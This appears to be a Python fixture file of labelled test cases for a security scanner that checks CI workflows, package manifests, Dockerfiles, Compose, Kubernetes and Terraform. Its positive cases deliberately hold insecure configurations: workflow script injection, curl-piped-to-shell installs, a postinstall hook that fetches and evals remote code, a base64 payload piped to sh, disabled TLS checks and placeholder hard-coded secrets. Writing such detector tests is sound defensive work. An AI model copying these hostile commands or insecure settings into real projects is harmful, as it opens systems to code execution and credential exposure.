"""Labelled corpus for the supply-chain/CI/IaC rules in rules_infra.py.

Each case is (path, expected rules, content). An empty tuple means the file
is innocent and must produce no findings at all. Expected rules are in the
order analyze_infra returns them (by line, then rule id).
"""

_SHA = "0123456789abcdef0123456789abcdef01234567"  # 40 hex chars
_WF = ".github/workflows/ci.yml"
_COMPOSE = "docker-compose.yml"
_K8S = "k8s/deployment.yaml"
_TF = "infra/main.tf"

CASES_INFRA: list[tuple[str, tuple[str, ...], str]] = [
    # --- GitHub Actions: script injection -----------------------------------
    (_WF, ("ci/script-injection",),
     "on: issues\njobs:\n  triage:\n    runs-on: ubuntu-latest\n    steps:\n"
     "      - run: echo \"${{ github.event.issue.title }}\"\n"),
    (_WF, ("ci/script-injection",),
     "on: issue_comment\njobs:\n  reply:\n    runs-on: ubuntu-latest\n    steps:\n"
     "      - uses: actions/github-script@" + _SHA + "\n        with:\n"
     "          script: |\n"
     "            const body = `${{ github.event.comment.body }}`;\n"),
    (_WF, ("ci/script-injection",),
     "on: pull_request\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
     "      - run: git checkout ${{ github.head_ref }}\n"),
    # The safe pattern: untrusted text through env:, never interpolated.
    (_WF, (),
     "on: issues\npermissions:\n  contents: read\njobs:\n  triage:\n"
     "    runs-on: ubuntu-latest\n    steps:\n"
     "      - uses: actions/checkout@" + _SHA + "\n"
     "      - env:\n          TITLE: ${{ github.event.issue.title }}\n"
     "        run: echo \"$TITLE\"\n"
     "      - run: echo \"${{ github.sha }}\"\n"),
    # --- GitHub Actions: dangerous checkout ---------------------------------
    (_WF, ("ci/dangerous-checkout",),
     "on: pull_request_target\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
     "      - uses: actions/checkout@" + _SHA + "\n        with:\n"
     "          ref: ${{ github.event.pull_request.head.sha }}\n"),
    (_WF, ("ci/dangerous-checkout",),
     "on:\n  workflow_run:\n    workflows: [CI]\njobs:\n  build:\n"
     "    runs-on: ubuntu-latest\n    steps:\n"
     "      - uses: actions/checkout@" + _SHA + "\n        with:\n"
     "          ref: ${{ github.event.workflow_run.head_branch }}\n"),
    # pull_request_target checking out the base (the default) is the safe shape.
    (_WF, (),
     "on: pull_request_target\njobs:\n  label:\n    runs-on: ubuntu-latest\n    steps:\n"
     "      - uses: actions/checkout@" + _SHA + "\n"
     "      - run: ./scripts/label.sh\n"),
    (_WF, (),
     "on: pull_request\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
     "      - uses: actions/checkout@" + _SHA + "\n        with:\n"
     "          ref: ${{ github.event.pull_request.head.sha }}\n"),
    # --- GitHub Actions: unpinned actions -----------------------------------
    (_WF, ("ci/unpinned-action",),
     "on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
     "      - uses: some-org/some-action@main\n"),
    (_WF, ("ci/unpinned-action",),
     "on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
     "      - uses: actions/checkout@v4\n"),
    (_WF, ("ci/unpinned-action",),
     "on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
     "      - uses: docker://alpine:3.19\n"),
    (_WF, (),
     "on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
     "      - uses: actions/checkout@" + _SHA + " # v4\n"
     "      - uses: ./.github/actions/local-step\n"),
    # --- GitHub Actions: permissions, secret echo, shell hazards ------------
    (_WF, ("ci/broad-permissions",),
     "on: push\npermissions: write-all\njobs:\n  build:\n    runs-on: ubuntu-latest\n"),
    (_WF, ("ci/broad-permissions",),
     "on: push\npermissions:\n  contents: write\njobs:\n  build:\n"
     "    runs-on: ubuntu-latest\n"),
    # Job-scoped write is the least-privilege pattern, not a finding.
    (_WF, (),
     "on: push\npermissions:\n  contents: read\njobs:\n  release:\n"
     "    runs-on: ubuntu-latest\n    permissions:\n      contents: write\n"
     "    steps:\n      - run: ./scripts/release.sh\n"),
    (_WF, ("ci/secret-echo",),
     "on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
     "      - run: echo \"${{ secrets.DEPLOY_TOKEN }}\"\n"),
    (_WF, (),
     "on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
     "      - run: echo \"::add-mask::${{ secrets.DEPLOY_TOKEN }}\"\n"),
    (_WF, ("infra/curl-pipe-shell",),
     "on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
     "      - run: curl -fsSL https://example.com/install.sh | sh\n"),
    (_WF, ("infra/tls-verify-off",),
     "on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n"
     "      - run: curl -k https://example.com/artifact.tgz -o artifact.tgz\n"),
    (_WF, ("infra/tls-verify-off",),
     "on: push\nenv:\n  NODE_TLS_REJECT_UNAUTHORIZED: \"0\"\njobs:\n  build:\n"
     "    runs-on: ubuntu-latest\n"),
    # --- Shell scripts --------------------------------------------------------
    ("scripts/install.sh", ("infra/curl-pipe-shell",),
     "#!/bin/sh\nwget -qO- https://example.com/install.sh | sudo bash\n"),
    ("scripts/install.sh", ("infra/tls-verify-off",),
     "#!/bin/sh\nexport GIT_SSL_NO_VERIFY=1\ngit clone https://example.com/repo.git\n"),
    ("scripts/install.sh", (),
     "#!/bin/sh\ncurl -fsSL https://example.com/tool.tgz -o tool.tgz\n"
     "echo \"abc123  tool.tgz\" | sha256sum -c -\n"),
    # --- package.json ---------------------------------------------------------
    ("package.json", ("infra/curl-pipe-shell",),
     '{\n  "scripts": {\n'
     '    "postinstall": "curl -fsSL https://example.com/setup.sh | sh"\n  }\n}\n'),
    ("package.json", ("supply/install-script",),
     '{\n  "scripts": {\n'
     '    "postinstall": "node -e \\"require(\'https\').get('
     "'https://example.com/x.js', r => { let d = ''; "
     "r.on('data', c => d += c); r.on('end', () => eval(d)); })\\\"\"\n  }\n}\n"),
    ("package.json", ("supply/install-script",),
     '{\n  "scripts": {\n'
     '    "prepare": "echo aGVsbG8gd29ybGQ= | base64 -d | sh"\n  }\n}\n'),
    ("package.json", (),
     '{\n  "scripts": {\n    "postinstall": "node scripts/build.js",\n'
     '    "prepare": "husky"\n  }\n}\n'),
    ("package.json", ("supply/unpinned-dependency",),
     '{\n  "dependencies": {\n    "left-pad": "github:example/left-pad#main"\n  }\n}\n'),
    ("package.json", ("supply/unpinned-dependency",),
     '{\n  "dependencies": {\n'
     '    "widget": "https://example.com/widget-1.0.0.tgz"\n  }\n}\n'),
    ("package.json", (),
     '{\n  "dependencies": {\n    "react": "^19.0.0",\n'
     '    "pinned": "git+https://github.com/example/pinned.git#' + _SHA + '",\n'
     '    "local": "file:../local-lib"\n  }\n}\n'),
    # --- requirements / pyproject ---------------------------------------------
    ("requirements.txt", ("supply/insecure-index",),
     "--extra-index-url https://pypi.example.com/simple\nrequests==2.32.3\n"),
    ("requirements.txt", ("supply/insecure-index",),
     "--index-url http://pypi.example.com/simple\nrequests==2.32.3\n"),
    ("requirements.txt", ("supply/insecure-index",),
     "--trusted-host pypi.example.com\nrequests==2.32.3\n"),
    ("requirements.txt", ("supply/unpinned-dependency",),
     "git+https://github.com/example/pkg.git@main#egg=pkg\n"),
    ("requirements.txt", ("supply/unpinned-dependency",),
     "pkg @ https://example.com/pkg-1.0-py3-none-any.whl\n"),
    ("requirements.txt", (),
     "--index-url https://pypi.example.com/simple\n"
     "requests==2.32.3\n"
     "git+https://github.com/example/pkg.git@" + _SHA + "#egg=pkg\n"
     "other @ https://example.com/other-1.0-py3-none-any.whl#sha256=abcdef0123\n"),
    ("pyproject.toml", ("supply/insecure-index",),
     '[project]\nname = "app"\ndependencies = ["requests>=2"]\n\n'
     '[tool.uv]\nextra-index-url = ["https://pypi.example.com/simple"]\n'),
    ("pyproject.toml", ("supply/unpinned-dependency",),
     '[project]\nname = "app"\n'
     'dependencies = ["pkg @ https://example.com/pkg-1.0-py3-none-any.whl"]\n'),
    ("pyproject.toml", ("supply/unpinned-dependency",),
     '[tool.poetry.dependencies]\npython = "^3.12"\n'
     'pkg = {git = "https://github.com/example/pkg.git", branch = "main"}\n'),
    ("pyproject.toml", (),
     '[project]\nname = "app"\ndependencies = ["requests>=2"]\n\n'
     '[tool.uv.sources]\n'
     'pkg = {git = "https://github.com/example/pkg.git", rev = "' + _SHA + '"}\n'),
    # --- .npmrc ---------------------------------------------------------------
    (".npmrc", ("supply/insecure-index", "infra/tls-verify-off", "infra/secret-literal"),
     "registry=http://registry.example.com/\n"
     "strict-ssl=false\n"
     "//registry.example.com/:_authToken=npm_tokenvalue123456\n"),
    (".npmrc", (),
     "registry=https://registry.npmjs.org/\n"
     "strict-ssl=true\n"
     "//registry.npmjs.org/:_authToken=${NPM_TOKEN}\n"),
    # --- Dockerfile -----------------------------------------------------------
    ("Dockerfile", ("docker/unpinned-base",),
     "FROM python\nWORKDIR /app\n"),
    ("Dockerfile", ("docker/unpinned-base",),
     "FROM python:latest\nWORKDIR /app\n"),
    ("Dockerfile", (),
     "FROM python:3.12-slim AS base\nWORKDIR /app\nFROM base\nUSER app\n"),
    ("Dockerfile", ("infra/secret-literal",),
     "FROM python:3.12-slim\nENV API_KEY=live-key-123456789\n"),
    ("Dockerfile", (),
     "FROM python:3.12-slim\nARG API_KEY\nENV API_KEY=${API_KEY}\n"),
    ("Dockerfile", ("docker/add-remote-no-checksum",),
     "FROM python:3.12-slim\nADD https://example.com/tool.tar.gz /opt/tool.tar.gz\n"),
    ("Dockerfile", (),
     "FROM python:3.12-slim\n"
     "ADD --checksum=sha256:abcdef0123 https://example.com/tool.tar.gz /opt/\n"
     "COPY app.py /app/app.py\n"),
    ("Dockerfile", ("infra/curl-pipe-shell", "docker/chmod-777"),
     "FROM python:3.12-slim\n"
     "RUN curl -fsSL https://example.com/install.sh | bash\n"
     "RUN chmod -R 777 /app/data\n"),
    ("Dockerfile", ("docker/root-user",),
     "FROM python:3.12-slim\nUSER root\n"),
    ("Dockerfile", ("infra/tls-verify-off",),
     "FROM python:3.12-slim\nRUN curl -ksSL https://example.com/x.tgz -o x.tgz\n"),
    ("Dockerfile", ("infra/tls-verify-off",),
     "FROM node:22-slim\nENV NODE_TLS_REJECT_UNAUTHORIZED=0\n"),
    ("Dockerfile", (),
     "FROM python:3.12-slim\n"
     "RUN curl -fsSL https://example.com/x.tgz -o x.tgz && sha256sum -c x.sha256\n"
     "USER 1000\n"),
    # --- docker-compose -------------------------------------------------------
    (_COMPOSE, ("compose/privileged",),
     "services:\n  app:\n    image: app:1.0\n    privileged: true\n"),
    (_COMPOSE, ("compose/host-namespace", "compose/host-namespace"),
     "services:\n  app:\n    image: app:1.0\n    network_mode: host\n    pid: host\n"),
    (_COMPOSE, ("compose/dangerous-capability",),
     "services:\n  app:\n    image: app:1.0\n    cap_add:\n      - SYS_ADMIN\n"),
    (_COMPOSE, ("compose/docker-socket",),
     "services:\n  agent:\n    image: agent:1.0\n    volumes:\n"
     "      - /var/run/docker.sock:/var/run/docker.sock\n"),
    (_COMPOSE, ("infra/secret-literal",),
     "services:\n  db:\n    image: postgres:16\n    environment:\n"
     "      POSTGRES_PASSWORD: correct-horse-battery\n"),
    (_COMPOSE, ("infra/secret-literal",),
     "services:\n  app:\n    image: app:1.0\n    environment:\n"
     "      - API_TOKEN=token-value-123456\n"),
    (_COMPOSE, ("compose/db-port-exposed",),
     "services:\n  db:\n    image: postgres:16\n    ports:\n"
     "      - \"5432:5432\"\n"),
    (_COMPOSE, ("compose/db-port-exposed",),
     "services:\n  cache:\n    image: redis:7\n    ports:\n"
     "      - target: 6379\n        published: 6379\n"),
    (_COMPOSE, (),
     "services:\n  db:\n    image: postgres:16\n    privileged: false\n"
     "    cap_add:\n      - NET_BIND_SERVICE\n"
     "    environment:\n      POSTGRES_PASSWORD: ${POSTGRES_PASSWORD:?required}\n"
     "    ports:\n      - \"127.0.0.1:5432:5432\"\n"
     "      - \"8080:80\"\n"
     "    volumes:\n      - db-data:/var/lib/postgresql/data\n"),
    # --- Kubernetes -----------------------------------------------------------
    (_K8S, ("k8s/privileged",),
     "apiVersion: apps/v1\nkind: Deployment\nspec:\n  template:\n    spec:\n"
     "      containers:\n        - name: app\n          image: app:1.0\n"
     "          securityContext:\n            privileged: true\n"),
    (_K8S, ("k8s/host-namespace", "k8s/host-namespace"),
     "apiVersion: apps/v1\nkind: Deployment\nspec:\n  template:\n    spec:\n"
     "      hostNetwork: true\n      hostPID: true\n"
     "      containers:\n        - name: app\n          image: app:1.0\n"),
    (_K8S, ("k8s/hostpath-dangerous",),
     "apiVersion: v1\nkind: Pod\nspec:\n  containers:\n    - name: app\n"
     "      image: app:1.0\n  volumes:\n    - name: host-root\n"
     "      hostPath:\n        path: /\n"),
    (_K8S, ("k8s/hostpath-dangerous",),
     "apiVersion: v1\nkind: Pod\nspec:\n  containers:\n    - name: agent\n"
     "      image: agent:1.0\n  volumes:\n    - name: docker\n"
     "      hostPath:\n        path: /run/docker.sock\n"),
    (_K8S, ("k8s/dangerous-capability",),
     "apiVersion: v1\nkind: Pod\nspec:\n  containers:\n    - name: app\n"
     "      image: app:1.0\n      securityContext:\n        capabilities:\n"
     "          add: [\"SYS_ADMIN\"]\n"),
    (_K8S, ("k8s/privilege-escalation", "k8s/root-user"),
     "apiVersion: v1\nkind: Pod\nspec:\n  containers:\n    - name: app\n"
     "      image: app:1.0\n      securityContext:\n"
     "        allowPrivilegeEscalation: true\n        runAsUser: 0\n"),
    ("k8s/secret.yaml", ("infra/secret-literal",),
     "apiVersion: v1\nkind: Secret\nmetadata:\n  name: db\nstringData:\n"
     "  password: correct-horse-battery\n"),
    (_K8S, (),
     "apiVersion: apps/v1\nkind: Deployment\nspec:\n  template:\n    spec:\n"
     "      hostNetwork: false\n      containers:\n        - name: app\n"
     "          image: app:1.0\n          securityContext:\n"
     "            privileged: false\n            allowPrivilegeEscalation: false\n"
     "            runAsUser: 1000\n            capabilities:\n"
     "              drop: [\"ALL\"]\n"
     "      volumes:\n        - name: data\n          hostPath:\n"
     "            path: /var/lib/app-data\n"
     "---\napiVersion: networking.k8s.io/v1\nkind: Ingress\nspec:\n  rules:\n"
     "    - http:\n        paths:\n          - path: /\n"),
    ("k8s/secret.yaml", (),
     "apiVersion: v1\nkind: Secret\nmetadata:\n  name: db\nstringData:\n"
     "  password: changeme\n"),
    # --- Terraform ------------------------------------------------------------
    (_TF, ("tf/open-security-group",),
     'resource "aws_security_group" "ssh" {\n  ingress {\n'
     "    from_port   = 22\n    to_port     = 22\n"
     '    protocol    = "tcp"\n    cidr_blocks = ["0.0.0.0/0"]\n  }\n}\n'),
    (_TF, ("tf/open-security-group",),
     'resource "aws_security_group" "all" {\n  ingress {\n'
     "    from_port   = 0\n    to_port     = 0\n"
     '    protocol    = "-1"\n    cidr_blocks = ["0.0.0.0/0"]\n  }\n}\n'),
    (_TF, ("tf/open-security-group",),
     'resource "aws_vpc_security_group_ingress_rule" "db" {\n'
     '  ip_protocol = "tcp"\n  from_port   = 5432\n  to_port     = 5432\n'
     '  cidr_ipv4   = "0.0.0.0/0"\n}\n'),
    # Public web ports and open egress are normal; a bare CIDR proves nothing.
    (_TF, (),
     'resource "aws_security_group" "web" {\n  ingress {\n'
     "    from_port   = 443\n    to_port     = 443\n"
     '    protocol    = "tcp"\n    cidr_blocks = ["0.0.0.0/0"]\n  }\n'
     "  egress {\n    from_port   = 0\n    to_port     = 0\n"
     '    protocol    = "-1"\n    cidr_blocks = ["0.0.0.0/0"]\n  }\n}\n'
     'variable "office_cidr" {\n  default = "0.0.0.0/0"\n}\n'),
    (_TF, ("tf/public-acl",),
     'resource "aws_s3_bucket" "assets" {\n  acl = "public-read"\n}\n'),
    (_TF, ("tf/public-access-block-off", "tf/publicly-accessible",
           "tf/unencrypted-storage"),
     'resource "aws_s3_bucket_public_access_block" "assets" {\n'
     "  block_public_acls = false\n}\n"
     'resource "aws_db_instance" "db" {\n'
     "  publicly_accessible = true\n  storage_encrypted   = false\n}\n"),
    (_TF, ("tf/wildcard-principal",),
     'resource "aws_s3_bucket_policy" "assets" {\n  policy = jsonencode({\n'
     "    Statement = [{\n      Effect    = \"Allow\"\n"
     '      Principal = "*"\n      Action    = "s3:GetObject"\n'
     '      Resource  = "arn:aws:s3:::assets/*"\n    }]\n  })\n}\n'),
    (_TF, (),
     'resource "aws_s3_bucket_policy" "assets" {\n  policy = jsonencode({\n'
     "    Statement = [{\n      Effect    = \"Allow\"\n"
     '      Principal = "*"\n      Action    = "s3:GetObject"\n'
     '      Resource  = "arn:aws:s3:::assets/*"\n'
     "      Condition = { StringEquals = { \"aws:PrincipalOrgID\" = \"o-example\" } }\n"
     "    }]\n  })\n}\n"),
    (_TF, ("tf/wildcard-iam",),
     'resource "aws_iam_policy" "admin" {\n  policy = jsonencode({\n'
     "    Statement = [{\n      Effect   = \"Allow\"\n"
     '      Action   = "*"\n      Resource = "*"\n    }]\n  })\n}\n'),
    (_TF, (),
     'resource "aws_iam_policy" "reader" {\n  policy = jsonencode({\n'
     "    Statement = [{\n      Effect   = \"Allow\"\n"
     '      Action   = ["s3:GetObject"]\n'
     '      Resource = ["arn:aws:s3:::assets/*"]\n    }]\n  })\n}\n'),
    # --- .env and service-account JSON ----------------------------------------
    (".env", ("infra/secret-literal", "infra/secret-literal"),
     "DEBUG=false\nDATABASE_PASSWORD=correct-horse-battery\n"
     "API_TOKEN=token-value-123456\n"),
    (".env", ("infra/secret-literal",),
"DATABASE_URL=postgres://app:correct-horse@db:5432/app\n"),  # codeguardian:ignore=any/leaked-key
    (".env.example", (),
     "DATABASE_PASSWORD=correct-horse-battery\nAPI_TOKEN=token-value-123456\n"),
    (".env", (),
     "DEBUG=true\nDATABASE_PASSWORD=changeme\n"
     "DATABASE_URL=postgres://app:${DB_PASSWORD}@db:5432/app\n"
     "NODE_TLS_REJECT_UNAUTHORIZED=1\n"),
    ("service-account.json", ("infra/secret-literal",),
     '{\n  "type": "service_account",\n'
     '  "private_key_id": "abc123",\n'
     '  "private_key": "-----BEGIN PRIVATE KEY-----\\n'  # codeguardian:ignore=any/leaked-key
     "MIIEvQIBADANBgkqhkiG9w0BAQEFAASC\\n"
     '-----END PRIVATE KEY-----\\n",\n'
     '  "client_email": "app@example.iam.gserviceaccount.com"\n}\n'),
    ("service-account.json", (),
     '{\n  "type": "service_account",\n  "private_key": "",\n'
     '  "client_email": "app@example.iam.gserviceaccount.com"\n}\n'),
    # --- Literal secrets in env: maps, other interpreters ---------------------
    (_WF, ("infra/secret-literal",),
     "on: push\nenv:\n  API_TOKEN: token-value-123456\njobs:\n  build:\n"
     "    runs-on: ubuntu-latest\n"),
    (_K8S, ("infra/secret-literal",),
     "apiVersion: v1\nkind: Pod\nspec:\n  containers:\n    - name: app\n"
     "      image: app:1.0\n      env:\n        - name: DB_PASSWORD\n"
     "          value: correct-horse-battery\n"),
    (_K8S, (),
     "apiVersion: v1\nkind: Pod\nspec:\n  containers:\n    - name: app\n"
     "      image: app:1.0\n      env:\n        - name: DB_PASSWORD\n"
     "          valueFrom:\n            secretKeyRef:\n"
     "              name: db-secret\n              key: password\n"),
    (_COMPOSE, ("infra/secret-literal",),
     "services:\n  app:\n    image: app:1.0\n"
     "    environment: [\"DB_PASSWORD=correct-horse-battery\"]\n"),
    ("scripts/install.sh", ("infra/curl-pipe-shell",),
     "#!/bin/sh\ncurl -fsSL https://example.com/setup.py | python3\n"),
]
